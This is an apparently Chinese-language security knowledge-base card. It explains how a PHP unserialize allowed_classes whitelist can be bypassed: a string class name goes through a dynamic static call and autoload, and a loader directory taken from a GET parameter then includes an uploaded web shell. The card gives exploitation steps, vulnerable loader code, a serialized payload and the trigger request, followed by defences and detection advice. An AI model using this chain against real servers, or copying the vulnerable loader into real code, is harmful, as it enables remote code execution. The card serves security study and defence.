---
id: web-php-file-inclusion-autoload-string-classname-dynamic-static-call-dir-include
title: allowed_classes 白名单下 unserialize 仍返回可控类名字符串：$var::method() 动态静态调用触发 spl_autoload，自定义加载器目录取自 $_GET 参数 → include 上传 shell
type: scenario
domain: web
path: web/php/file-inclusion
technique: php-autoload-string-classname-static-call-controlled-dir-include
tags:
- php
- file-inclusion
- autoload
- spl-autoload-register
- unserialize
- allowed-classes
- variable-class
- dynamic-static-call
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1395
  verified_at: '2026-12-19T20:57:21+08:00'
  notes: 已对照原文核对：allowed_classes 下 unserialize 仍返回字符串、$session::getTime() 动态静态调用触发 spl_autoload、inner_autoload 的 $__custom=$_GET[s] 目录拼接与 include、上传 shell 文件名作类名、s=img/upload/ 请求触发均与原文一致；dedup top 候选均 related 非同一链；无受影响版本。
url: /docs/web/php/file-inclusion/web-php-file-inclusion-autoload-string-classname-dynamic-static-call-dir-include/
draft: false
kb_aliases:
- allowed_classes 字符串类名绕过
- unserialize 返回字符串 静态调用
- spl_autoload_register 目录参数可控
- 自动加载器 任意文件包含
- 字符串类名 ::方法调用 触发 autoload
- 自定义 autoload include 上传文件
---

## 一句话结论

`unserialize($x, ["allowed_classes" => ["Expected"]])` 只限制对象实例化，`s:L:"..."` 仍原样返回为字符串；若调用方随后对返回值做动态静态调用 `$x::method()`，PHP 会把该字符串当作类名并触发 autoload。当自定义 `spl_autoload_register` 加载器把类名拼进“部分来自请求参数的搜索目录”（如 `$__custom = $_GET['s']`）再 `include` 时，攻击者用上传 shell 的文件名作类名、用请求参数指到上传目录，就能让 autoload 包含并执行上传的 PHP 文件——类白名单没有阻止任意类名字符串进入自动加载。

## 原理

- **allowed_classes 不拦字符串**：反序列化白名单只作用于对象（`O:`/`C:`），不在白名单的类被替换为 `__PHP_Incomplete_Class` 或拒绝实例化；字符串 `s:`、整数等标量不受限制，原样返回。攻击者把可控序列化串写成 `s:L:"<类名>";` 时，`unserialize()` 的返回值就是该字符串。
- **字符串类名的动态静态调用**：PHP 支持 `$cls = "Foo"; $cls::bar();`，等价于 `Foo::bar()`。当 `Foo` 尚未定义时，该调用会经类查找触发自动加载（`spl_autoload_call`），**不要求 `$cls` 是对象**——来自 `unserialize()` 的字符串同样会触发。即使代码本意是反序列化出 `Session` 对象再调 `Session::getTime()`，攻击者换成字符串后，`$session::getTime(time())` 仍以该字符串为类名去 autoload。
- **可控目录的自定义加载器**：`spl_autoload_register('inner_autoload')` 的 `inner_autoload($class)` 按 `array('model','include','controller/<module>', $__custom)` 依次拼 `APP_DIR/<dir>/<class>.php`，存在即 `include`；其中 `$__custom` 直接来自 `strtolower($_GET['s'])`（`$__module` 来自 `$_GET['m']`），`$class` 仅做 `str_replace('\\','/')`。
- **落地**：先上传一个随机文件名的 PHP shell 到 `img/upload/`，让 `$_SESSION['data']` 反序列化结果为字符串 `s:<LEN>:"<文件名>";`，并带 `s=img/upload/` 请求触发 `$session::getTime()`；autoload 拼出的 `APP_DIR/img/upload/<文件名>.php` 存在并被 include，shell 代码执行。include 之后 PHP 才因“类未定义”报致命错误，不影响已执行的代码。

## 触发条件

- 代码对 `unserialize(...)`（尤其带 `allowed_classes` 白名单）的返回值做动态静态调用 `$var::method()`，或把可控字符串当类名传入 `new`/`class_exists` 等会触发 autoload 的位置。
- 存在自定义 autoload（`spl_autoload_register`/`__autoload`），其搜索目录或路径前缀含用户可控成分（请求参数、模块名、上传目录等），并 `include`/`require` `<dir>/<class>.php`。
- 攻击者可控制进入 `unserialize()` 的字符串（如 session 数据伪造、可控 cookie/参数），并能让返回值是任意类名字符串。
- 攻击者能把 PHP 文件上传/写入 autoload 能到达的目录，且知道或能枚举其文件名（类名）。

## 利用步骤

1. 找到允许上传 PHP 的目录（如 `img/upload/`），上传 shell，记录去掉 `.php` 的文件名，如 `28mlzz380bs8e4sr6e98xzqxbdx2lj9m`（32 字节）。
2. 让受控反序列化数据变成字符串类型：`s:32:"28mlzz380bs8e4sr6e98xzqxbdx2lj9m";`（`allowed_classes` 不限制字符串）。
3. 通过 session 伪造等途径使 `$_SESSION['data']` 等于该串（见关联卡）。
4. 请求带 `s=img/upload/`（自动加载目录参数，按拼接方式调整末尾斜杠），触发 `$session::getTime(time())`：以文件名为类名发生 autoload。
5. 加载器 `file_exists(APP_DIR/img/upload/28mlzz....php)` 命中并 include，shell 执行；随后可能出现 `Class '28mlzz...' not found` 致命错误。

## PoC

调用方与加载器（示意）：

```php
// 触发点：unserialize 的结果被直接做动态静态调用
$session = unserialize($_SESSION["data"], ["allowed_classes" => ["Session"]]);
$this->now = $session::getTime(time());   // 当 $session 为攻击者字符串时触发 autoload(该字符串)

// 自定义自动加载器：搜索目录含 $_GET['s']
spl_autoload_register('inner_autoload');
function inner_autoload($class) {
    GLOBAL $__module, $__custom;
    $class = str_replace("\\", "/", $class);
    foreach (array('model', 'include', 'controller' . (empty($__module) ? '' : DS . $__module), $__custom) as $dir) {
        $file = APP_DIR . DS . $dir . DS . $class . '.php';
        if (file_exists($file)) { include $file; return; }
    }
}
// $__custom = isset($_GET['s']) ? strtolower($_GET['s']) : 'custom';
```

```text
会话中的序列化串（作为 $_SESSION['data']）: s:32:"28mlzz380bs8e4sr6e98xzqxbdx2lj9m";
请求: GET /main/index?s=img/upload/
效果: include APP_DIR/img/upload/28mlzz380bs8e4sr6e98xzqxbdx2lj9m.php
```

```php
// 语言语义最小验证：allowed_classes 不拦字符串；字符串静态调用照常触发 autoload
class A { public static function test() { echo "hacked"; } }
class B {}
$a = unserialize('s:1:"A";', ["allowed_classes" => ["B"]]);  // string(1) "A"
$a::test();   // 触发 autoload('A') → 加载 A 后输出 hacked
```

## 变体与关联

- **变体**：其它会触发 autoload 的入口同样可用：`new $className`、`class_exists($className)`、`$className::method()`、`call_user_func([$className, ...])` 等。
- **变体**：若加载器直接把类名拼进路径（`include $class;` 或 `include $class . '.php'`），且 PHP 7.2 以前不校验类名字符集，类名可带 `/`、`..` 直接路径穿越读文件/包含任意 PHP（见关联卡）；本卡是目录参数可控、类名保持合法。
- **关联**：`web-php-file-inclusion-autoload-classname-traversal-include`（`__autoload` 直接 include 类名 + `class_exists($_GET['c'])` 穿越）、`web-php-rce-spl-autoload-direct-include-inc-webshell`（`spl_autoload` 直接调用与 `.inc` 免杀）、`web-php-file-inclusion-php72-autoload-classname-filter-builtin-simplexml-xxe`（PHP 7.2+ 类名过滤后改用内置类）。
- **关联**：`web-php-deserialization-session-db-update-escape-length-desync-key-overwrite`（如何把 `$_SESSION['data']` 变成攻击者指定的字符串，给本卡提供 `unserialize` 输入）。

## 检测与防御

- 对 `unserialize()` 返回值先做类型/实例校验（`is_object($x) && $x instanceof Session`）再调用方法；不要用反序列化结果做动态类名的静态调用。
- `allowed_classes` 收紧为 `false` 或最小集合的同时，调用点也必须验证返回值类型——白名单只防对象，不防字符串。
- autoload 搜索目录禁止包含用户可控参数；类名限定 `^[A-Za-z_][A-Za-z0-9_]*$`，路径映射用固定前缀（PSR-4/类映射表）。
- 上传目录禁止 PHP 执行，并确保 autoload/include 路径不覆盖上传目录。
- 检测：请求参数出现目录片段（如 `s=img/upload/`）后紧跟 `Class '...' not found` 致命错误；autoload include 的来源位于上传目录；随机文件名 PHP 上传与随后请求的强关联。
